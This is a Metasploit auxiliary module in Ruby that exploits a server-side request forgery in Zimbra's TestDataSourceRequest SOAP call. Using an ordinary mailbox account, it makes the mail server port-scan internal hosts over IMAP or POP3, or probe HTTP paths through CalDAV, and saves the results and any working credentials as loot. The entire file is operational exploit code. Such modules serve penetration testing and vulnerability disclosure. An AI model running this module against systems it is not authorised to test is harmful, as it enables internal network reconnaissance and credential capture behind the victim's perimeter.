# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'json'
require 'msf/core/exploit/remote/http/zimbra/loot'
require 'msf/core/exploit/remote/http/zimbra/data_source'

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HTTP::Zimbra::DataSource
  include Msf::Exploit::Remote::HTTP::Zimbra::Loot
  prepend Msf::Exploit::Remote::AutoCheck

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Zimbra Collaboration DataSource Testing SSRF',
        'Description' => %q{
          An ordinary mailbox account can use TestDataSourceRequest to connect
          to hosts reachable by the mailbox server. This module probes selected
          TCP ports through IMAP or POP3, or requests a fallback HTTP path using
          CalDAV. It preserves the returned protocol evidence without treating
          timeouts or arbitrary error messages as open ports. No persistent
          datasource is created. Zimbra 10.1.16 and 10.1.20 through 10.1.23 are
          affected; the introduced release is unknown and no public fix is known.
        },
        'Author' => ['Jonah Burgess'], # Discovery, research, PoC and Metasploit module
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-93632'],
          ['URL', 'https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93632.md']
        ],
        'Actions' => [
          ['PORTSCAN', { 'Description' => 'Probe selected TCP ports through IMAP or POP3' }],
          ['PATHPROBE', { 'Description' => 'Probe one HTTP path through CalDAV discovery' }]
        ],
        'DefaultAction' => 'PORTSCAN',
        'DefaultOptions' => { 'RPORT' => 443, 'SSL' => true },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [IOC_IN_LOGS, ACCOUNT_LOCKOUTS],
          'Reliability' => []
        }
      )
    )
    register_options([
      OptString.new('USERNAME', [true, 'Ordinary Zimbra account']),
      OptString.new('PASSWORD', [true, 'Password for USERNAME']),
      OptString.new('SSRF_HOST', [true, 'One destination hostname or IP, resolved by Zimbra']),
      OptString.new('PORTS', [true, 'Destination ports for PORTSCAN', '22,25,80,110,143,443,993,995,7071,8080']),
      OptEnum.new('DS_TYPE', [true, 'Protocol used by PORTSCAN', 'imap', %w[imap pop3]]),
      OptEnum.new('CONN_TYPE', [true, 'Destination transport; tls means STARTTLS', 'cleartext', CONNECTION_TYPES]),
      OptPort.new('SSRF_PORT', [true, 'Destination port for PATHPROBE', 80]),
      OptString.new('SSRF_PATH', [true, 'CalDAV fallback principal path for PATHPROBE', '/'])
    ])
    register_advanced_options([
      OptString.new('DsUsername', [false, 'Username offered to the probed service; random when unset']),
      OptString.new('DsPassword', [false, 'Password offered to the probed service; random when unset']),
      OptInt.new('ProbeTimeout', [true, 'Seconds to wait for each SOAP request', 30])
    ])
  end

  def check
    reason = option_error
    return Exploit::CheckCode::Unknown(reason) if reason

    with_authenticated_session do |authentication|
      return Exploit::CheckCode::Unknown(display(authentication[:reason])) unless authentication[:status] == :success

      info = zimbra_get_info(authentication[:token])
      return Exploit::CheckCode::Unknown(display(info[:reason])) unless info[:status] == :success

      report_zimbra_service(info[:version], peerinfo: authentication[:peerinfo])
      version = info[:version]
      if version && (version == Rex::Version.new('10.1.16') || version.between?(Rex::Version.new('10.1.20'), Rex::Version.new('10.1.23')))
        return Exploit::CheckCode::Appears("Zimbra #{version} is in the confirmed affected releases")
      end

      Exploit::CheckCode::Detected('Zimbra account SOAP is accessible; the selected destination has not been probed')
    end
  end

  def run
    reason = option_error
    fail_with(Failure::BadConfig, reason) if reason
    with_authenticated_session do |authentication|
      fail_for_result!(authentication, 'Mailbox authentication')
      token = authentication[:token]

      info = zimbra_get_info(token)
      fail_for_result!(info, 'Mailbox identification')
      report_zimbra_service(info[:version], peerinfo: authentication[:peerinfo])
      username = datastore['DsUsername'].presence || Faker::Internet.username(specifier: 10)
      password = datastore['DsPassword'].presence || Rex::Text.rand_text_alphanumeric(24)
      reporting = zimbra_credential_report_context
      @probe_password = password
      ports = action.name == 'PATHPROBE' ? [datastore['SSRF_PORT']] : Rex::Socket.portspec_crack(datastore['PORTS']).uniq
      records = []
      failure = nil
      table = Rex::Text::Table.new('Header' => 'Destinations observed by Zimbra', 'Indent' => 1, 'Columns' => %w[Destination Result Evidence])
      ports.each do |port|
        result = zimbra_data_source_test(
          token, host: datastore['SSRF_HOST'], port: port,
                 type: action.name == 'PATHPROBE' ? 'caldav' : datastore['DS_TYPE'],
                 connection: datastore['CONN_TYPE'], credentials: { username: username, password: password },
                 principal: action.name == 'PATHPROBE' ? datastore['SSRF_PATH'] : nil,
                 timeout: datastore['ProbeTimeout']
        )
        failure = result unless %i[success unreachable].include?(result[:status])

        record = { host: datastore['SSRF_HOST'], port: port, state: result[:state] || :unknown, error: redact(result[:error] || result[:reason]) }
        record[:http_status] = result[:response_code] if result[:response_code]
        record[:credential] = { username: username } if result[:authenticated]
        records << record
        authority = Rex::Socket.to_authority(record[:host], port)
        table << [authority, record[:http_status] ? "HTTP #{record[:http_status]}" : record[:state].to_s, display(record[:error])]
        break if failure
      end
      print_line(table.to_s)

      # A remote loopback or split-DNS name is not a Framework workspace host.
      # Preserve the viewpoint in structured loot instead of inventing services.
      data = { via: { host: rhost, port: rport, ssl: ssl }, protocol: action.name == 'PATHPROBE' ? 'caldav' : datastore['DS_TYPE'], connection: datastore['CONN_TYPE'], principal: action.name == 'PATHPROBE' ? datastore['SSRF_PATH'] : nil, results: records }
      saved = zimbra_store_loot('zimbra.datasource.ssrf', 'application/json', rhost, JSON.pretty_generate(data), 'zimbra-datasource-results.json', 'Zimbra datasource connection results', @soap_service) do |path|
        print_good("Datasource results saved to #{path}")
      end
      zimbra_print_loot_warning(saved)
      record_datasource_credential(reporting, username, password) if records.any? { |record| record[:credential] }
      report_datasource_vulnerability if records.any? { |record| %i[authenticated responded http_response caldav_response].include?(record[:state]) }
      fail_for_result!(failure, 'Datasource test stopped after saving partial results') if failure
    end
  ensure
    @probe_password = nil
  end

  private

  def option_error
    return zimbra_mailbox_transport_error if zimbra_mailbox_transport_error

    error = zimbra_data_source_host_error(datastore['SSRF_HOST'])
    return error if error
    return 'ProbeTimeout must be between 1 and 300 seconds' unless datastore['ProbeTimeout'].to_i.between?(1, 300)
    return 'PATHPROBE supports cleartext or ssl, not STARTTLS' if action.name == 'PATHPROBE' && datastore['CONN_TYPE'] == 'tls'
    return 'SSRF_PATH must start with one slash and contain no spaces or controls' if action.name == 'PATHPROBE' && (!datastore['SSRF_PATH'].to_s.start_with?('/') || datastore['SSRF_PATH'].start_with?('//') || datastore['SSRF_PATH'].bytesize > 4096 || datastore['SSRF_PATH'].match?(/[\x00-\x20\x7f]/))

    if action.name == 'PORTSCAN'
      return 'PORTS must be a comma-separated list of TCP ports or ranges' unless datastore['PORTS'].to_s.match?(/\A\d+(?:-\d+)?(?:,\d+(?:-\d+)?)*\z/)

      valid = datastore['PORTS'].split(',').all? do |part|
        bounds = part.split('-').map(&:to_i)
        bounds.all? { |port| port.between?(1, 65_535) } && (bounds.one? || bounds.first <= bounds.last)
      end
      return 'PORTS contains an invalid TCP port or reversed range' unless valid
    end
    zimbra_loot_directory_error
  end

  # Own the returned session before reporting can fail or be interrupted.
  # Both entry points leave through this ensure, including nonlocal returns.
  def with_authenticated_session
    @soap_service = nil
    username = zimbra_xml_string(datastore['USERNAME'])
    password = zimbra_xml_string(datastore['PASSWORD'])
    reporting = zimbra_credential_report_context
    result = nil
    # Keep a validated token reachable by ensure even when cancellation arrives
    # as authentication returns. Network waits remain cancellable.
    Thread.handle_interrupt(Object => :never) do
      result = Thread.handle_interrupt(Object => :on_blocking) { zimbra_authenticate(username, password) }
    end
    if result[:status] == :success
      report_zimbra_service(nil, peerinfo: result[:peerinfo])
      zimbra_store_valid_credential(reporting, user: username, private: password, proof: result[:http_code], peerinfo: result[:peerinfo])
    end
    yield result
  ensure
    close_session(result[:token]) if result && result[:status] == :success
  end

  def report_zimbra_service(version, peerinfo: nil)
    common = { host: zimbra_soap_peer_address(peerinfo) || rhost, port: rport, proto: 'tcp' }
    tcp = common.merge(name: 'tcp', parents: nil)
    web = ssl ? common.merge(name: 'https', parents: common.merge(name: 'ssl', parents: tcp)) : common.merge(name: 'http', parents: tcp)
    @soap_service = report_service(common.merge(name: 'zimbra-soap', info: version ? "Zimbra SOAP API #{version}" : 'Zimbra SOAP API', resource: { uri: normalize_uri(target_uri.path, 'service', 'soap') }, parents: web))
  rescue StandardError => e
    # Database adapters raise different exceptions; their messages can contain
    # inserted data. Optional inventory must not interrupt mailbox cleanup.
    print_warning("Zimbra service reporting failed (#{e.class})")
    @soap_service = nil
  end

  def report_datasource_vulnerability
    proof = 'TestDataSourceRequest returned protocol-specific evidence from an operator-selected destination'
    report_vuln(host: rhost, name: fullname, refs: references, service: @soap_service, info: proof)
  rescue StandardError => e
    print_warning("Datasource vulnerability reporting failed (#{e.class})")
  end

  def record_datasource_credential(reporting, username, password)
    # Record where the credential was obtained. A Login would incorrectly map
    # Zimbra's loopback or split-DNS destination into the operator's workspace.
    zimbra_store_valid_credential(reporting, user: username, private: password, login: false)
  end

  def close_session(token)
    result = zimbra_data_source_end_session(token)
    vprint_warning("Mailbox session cleanup: #{display(result[:reason])}") unless result[:status] == :success
  end

  def fail_for_result!(result, operation)
    return if result[:status] == :success

    reason = "#{operation}: #{display(result[:reason] || result[:status])}"
    case result[:status]
    when :unreachable
      fail_with(Failure::Unreachable, reason)
    when :bad_config
      fail_with(Failure::BadConfig, reason)
    when :auth_failed, :authentication_incomplete, :no_access
      fail_with(Failure::NoAccess, reason)
    when :soap_fault
      fail_with(Failure::NoAccess, reason)
    else
      fail_with(Failure::UnexpectedReply, reason)
    end
  end

  def display(value)
    redact(value).dump[1...-1]
  end

  def redact(value)
    text = value.to_s.dup
    [datastore['PASSWORD'], datastore['DsPassword'], @probe_password].select(&:present?).each do |secret|
      text.gsub!(secret, '<redacted>')
    end
    text
  end
end
